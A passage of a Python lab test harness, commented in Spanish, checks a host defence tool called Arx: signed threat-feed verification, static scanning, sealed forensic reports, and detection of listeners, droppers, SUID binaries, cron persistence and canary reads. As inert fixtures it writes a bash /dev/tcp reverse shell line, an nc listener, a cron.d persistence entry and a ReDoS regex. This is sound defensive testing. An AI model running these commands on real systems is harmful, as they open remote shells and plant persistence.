         "rules": [{"id": "x", "verdict": "malicious", "regex": "(a+)+$", "must_match": ["aaa"],
                    "must_not_match": ["b"]}]},
    ]}


def _tool():
    import importlib.util
    spec = importlib.util.spec_from_file_location("vaccine_tool", "/src/scripts/vaccine_tool.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def vaccine_sign():
    """Clave de usar y tirar: esto prueba el protocolo, no es la clave de ASL."""
    import base64
    import secrets
    tool = _tool()
    secret = secrets.token_bytes(32)
    signed = tool.signed_feed(_lab_feed(), secret)
    json.dump(signed, open("/work/feed.signed.json", "w"))
    evil = base64.b64decode(signed["payload"]).replace(b"185.220.101.50", b"185.220.101.66")
    json.dump({"payload": base64.b64encode(evil).decode(), "sig": signed["sig"]}, open("/work/feed.tampered.json", "w"))
    json.dump(tool.signed_feed(_lab_feed(), secrets.token_bytes(32)), open("/work/feed.other-key.json", "w"))
    open("/work/feed.pub", "w").write(tool.public_key(secret).hex())
    return 0


def vaccine_apply(pub, rule_expected):
    """En cada host: lo alterado y lo de otra clave no se abre; lo hostil no se aplica aunque esté
    firmado; y la regla vale o no según lo que haya en ESTE host."""
    from arx.modules import vaccines
    url = "http://attacker:8000/"
    tampered = vaccines.update(pubkey=pub, cfg={"vaccine_feed_url": url + "feed.tampered.json"})
    other = vaccines.update(pubkey=pub, cfg={"vaccine_feed_url": url + "feed.other-key.json"})
    refused = "signature" in str(tampered.get("reason")) and "signature" in str(other.get("reason"))
    untouched = not vaccines._load().get("applied")
    out = vaccines.update(pubkey=pub, cfg={"vaccine_feed_url": url + "feed.signed.json"})
    if not out.get("ok"):
        print(f"[FAIL] vacunas: no se pudo aplicar ({out.get('reason')})")
        return 1
    for r in out["rejected"]:
        print(f"  ✗ {r['id']}: {r['status']} — {r['reason']}")
    status = {r["id"]: r["status"] for r in out["rejected"]}
    hostile = status.get("lab-hostil-red") == "hostile" and status.get("lab-hostil-regex") == "hostile"
    rule_ok = ("lab-regla" in out["applied"]) if rule_expected == "valid" else status.get("lab-regla") == rule_expected
    ip_ok = "lab-ip" in out["applied"]
    # repetir un paquete antiguo no debe colar
    fired = False
    if rule_expected == "valid":
        sample = "/work/muestra-vacuna"
        open(sample, "w").write("#!/bin/sh\n# corre lab-minero-abc\n")
        fired = "MALICIOUS" in arx("scan", sample)
        os.unlink(sample)
    ok = refused and untouched and hostile and rule_ok and ip_ok and (fired or rule_expected != "valid")
    print(f"[{'PASS' if ok else 'FAIL'}] vacunas en este host: alterado y otra clave rechazados={refused} · "
          f"nada aplicado antes de la firma buena={untouched} · hostiles rechazadas={hostile} · "
          f"regla {rule_expected}={rule_ok} · IP aplicada={ip_ok}"
          + (f" · arx scan la usa={fired}" if rule_expected == "valid" else ""))
    return 0 if ok else 1


def vaccine_intel():
    from arx.modules import baseline, guard
    _slate()
    findings, outcomes = guard.sweep(baseline.load(), enforce=True, include_suid=False, cfg={})
    pair = next((p for p in zip(findings, outcomes) if p[0].get("kind") == "intel_ip"), None)
    blocked = "185.220.101.50" in _nft_set("block_ipv4")
    ok = pair is not None and blocked
    print(f"[{'PASS' if ok else 'FAIL'}] vacuna con IP: conexión viva detectada={pair is not None} · bloqueada={blocked}"
          + (f" · {pair[1]['status'][:70]}" if pair else ""))
    return 0 if ok else 1


def sandbox_scan():
    """F6 (Core): el analizador estático distingue un fichero MALICIOSO de uno benigno
    SIN ejecutar nada. El fixture malicioso es una línea de reverse shell INERTE (jamás
    se corre: solo se lee); el benigno es el dropper del L5 (una copia de `yes`).
    """
    mal = "/work/scan-fixture-malicioso"  # inerte: NUNCA se ejecuta, solo se analiza
    with open(mal, "w") as f:
        f.write("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.3/4444 0>&1\n")
    mal_ok = "MALICIOUS" in arx("scan", mal)
    benign = "/tmp/miner" if os.path.exists("/tmp/miner") else "/bin/true"
    benign_ok = "MALICIOUS" not in arx("scan", benign)
    os.unlink(mal)
    ok = mal_ok and benign_ok
    print(f"[{'PASS' if ok else 'FAIL'}] sandbox estático: fixture malicioso detectado={mal_ok} · "
          f"binario benigno NO marcado malicioso={benign_ok}")
    return 0 if ok else 1


def forensics_report():
    """F16: tras los ataques del lab, Arx arma un informe forense SELLADO (cadena de hash
    + HMAC) sobre los incidentes REALES acumulados, lo verifica, y una manipulación
    posterior de la cronología rompe el sellado."""
    from arx.modules import forensics
    rep = forensics.build_report()
    n = len(rep["timeline"])
    ok_intact, _ = forensics.verify(rep)
    tampered = json.loads(json.dumps(rep))
    broke = True
    if tampered["timeline"]:
        tampered["timeline"][0]["detail"] = "borrado por el intruso"
        valid, _ = forensics.verify(tampered)
        broke = not valid
    ok = n > 0 and ok_intact and broke
    print(f"[{'PASS' if ok else 'FAIL'}] F16 forense: {n} eventos en la cronología · "
          f"sellado válido={ok_intact} · manipulación detectada={broke}")
    return 0 if ok else 1


def levels():
    canary_path = None
    from arx.modules import canaries
    planted = canaries._load().get("canaries", [])
    if planted:
        canary_path = planted[0]["path"]

    print("\n── nivel 4: listener nuevo (4444) ──")
    sh("nohup nc -l 4444 >/dev/null 2>&1 &")
    time.sleep(1)
    sweep()
    nft = sh(["nft", "list", "set", "inet", "arx", "block_tcp"]).stdout
    ok = any("listen_ports" in i.get("detail", "") and "4444" in i.get("detail", "")
             for i in incidents()) and "4444" in nft
    report(4, ok, f"puerto detectado y bloqueado en nft: {'4444' in nft}")

    print("\n── nivel 5: dropper en /tmp ejecutado ──")
    sh("cp /usr/bin/yes /tmp/miner && chmod +x /tmp/miner")
    proc = subprocess.Popen(["/tmp/miner"], stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    time.sleep(1)
    sweep()
    time.sleep(1)
    try:
        st = sh(["ps", "-o", "stat=", "-p", str(proc.pid)]).stdout.strip()
    except Exception:
        st = "?"
    ok = st.startswith("T")
    report(5, ok, f"/tmp/miner suspendido (estado {st})")

    print("\n── nivel 7: binario SUID nuevo ──")
    sh("cp /usr/bin/id /tmp/sux && chmod u+s /tmp/sux")
    sweep()
    ok = any("suid" in i.get("detail", "").lower() and i.get("sev") in ("crit", "high")
             for i in incidents())
    report(7, ok, "integridad SUID disparó crit")

    print("\n── nivel 8: persistencia en cron.d → autorización → restauración ──")
    sh("echo '* * * * * root /bin/true' > /etc/cron.d/arxevil")
    sweep()
    pend = config.read_json(config.state_dir() / "pending_tier2.json", [])
    # el barrido puede haber encolado otros pendientes antes (p. ej. suid_set del L7):
    # el humano autoriza el de cron, no el primero de la fila
    item_id = next((p["id"] for p in pend
                    if p.get("kind") == "integrity"
                    and (p.get("target") or {}).get("file") == "cron"), None)
    restored, quarantined = False, False
    if item_id:
        from arx.modules import response
        # el humano autoriza (en la CLI real pide la palabra; aquí es el lab)
        item = response.authorize_pending(item_id)
        restored = bool(item and "restored" in (item.get("executed") or ""))
        import pathlib
        quarantined = any(p.name.startswith("q-") for p in
                          pathlib.Path(config.state_dir() / "vault").glob("q-*"))
        gone = not os.path.exists("/etc/cron.d/arxevil")
        report(8, restored and quarantined and gone,
               f"restaurado={restored} · hostil en cuarentena={quarantined} · "
               f"fichero hostil fuera de /etc/cron.d={gone}")
    else:
        report(8, False, "no se creó el pendiente Tier 2 de cron")

    print("\n── nivel 9: lectura del señuelo ──")
    if canary_path and os.path.exists(canary_path):
        sh(["cat", canary_path])
        time.sleep(1)
        sweep()
        ok = any(i.get("kind") == "canary" or "canar" in i.get("detail", "").lower()
                  for i in incidents())
        report(9, ok, "lectura del canario detectada (atime)")
    else:
        report(9, False, "no se pudo plantar el canario en el lab")

    print(f"\n══ SCOREBOARD: {sum(score)}/{len(score)} niveles superados ══")
    print("(niveles 1, 2 y 6 se validan en la fase de red: ver sus líneas arriba)")
    return 0 if all(score) else 1


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "all"
    if mode == "prep":
        return prep()
    if mode == "net-scan":
        return net_scan(sys.argv[2])
    if mode == "release":
        return release()
    if mode == "net-brute":
        return net_brute(sys.argv[2])
    if mode == "net-revsh":
        return net_revsh(sys.argv[2])
    if mode == "net-revsh-verify":
        return net_revsh_verify(sys.argv[2])
    if mode == "net-revsh-py":
        return net_revsh_py(sys.argv[2])
    if mode == "net-tarpit":
        return net_tarpit(sys.argv[2])
    if mode == "sandbox":
        return sandbox_scan()
    if mode == "forensics":
        return forensics_report()
    if mode == "hostile":
        return hostile()
    if mode == "identity":
        return identity()
    if mode == "identity-story":
        return identity_story(sys.argv[2])
    if mode == "identity-llm":
        return identity_llm(sys.argv[2])
    if mode == "operator":
        return operator(sys.argv[2], sys.argv[3])
    if mode == "identity-forged":
        return identity_forged()
    if mode == "identity-unlock":
        return identity_unlock()
    if mode == "uid0":
        return uid0()
    if mode == "webshell":
        return webshell()
    if mode == "proposal-apply":
        return proposal_apply()
    if mode == "proposal-revert":
        return proposal_revert()
    if mode == "vaccine-sign":
        return vaccine_sign()
    if mode == "vaccine-apply":
        return vaccine_apply(sys.argv[2], sys.argv[3])
    if mode == "vaccine-intel":
        return vaccine_intel()
    if mode == "forward-up":
        return forward_up()
    if mode == "forward-block":
        return forward_block(sys.argv[2])
    if mode == "levels":
        return levels()
    prep()
    return levels()


if __name__ == "__main__":
    sys.exit(main())
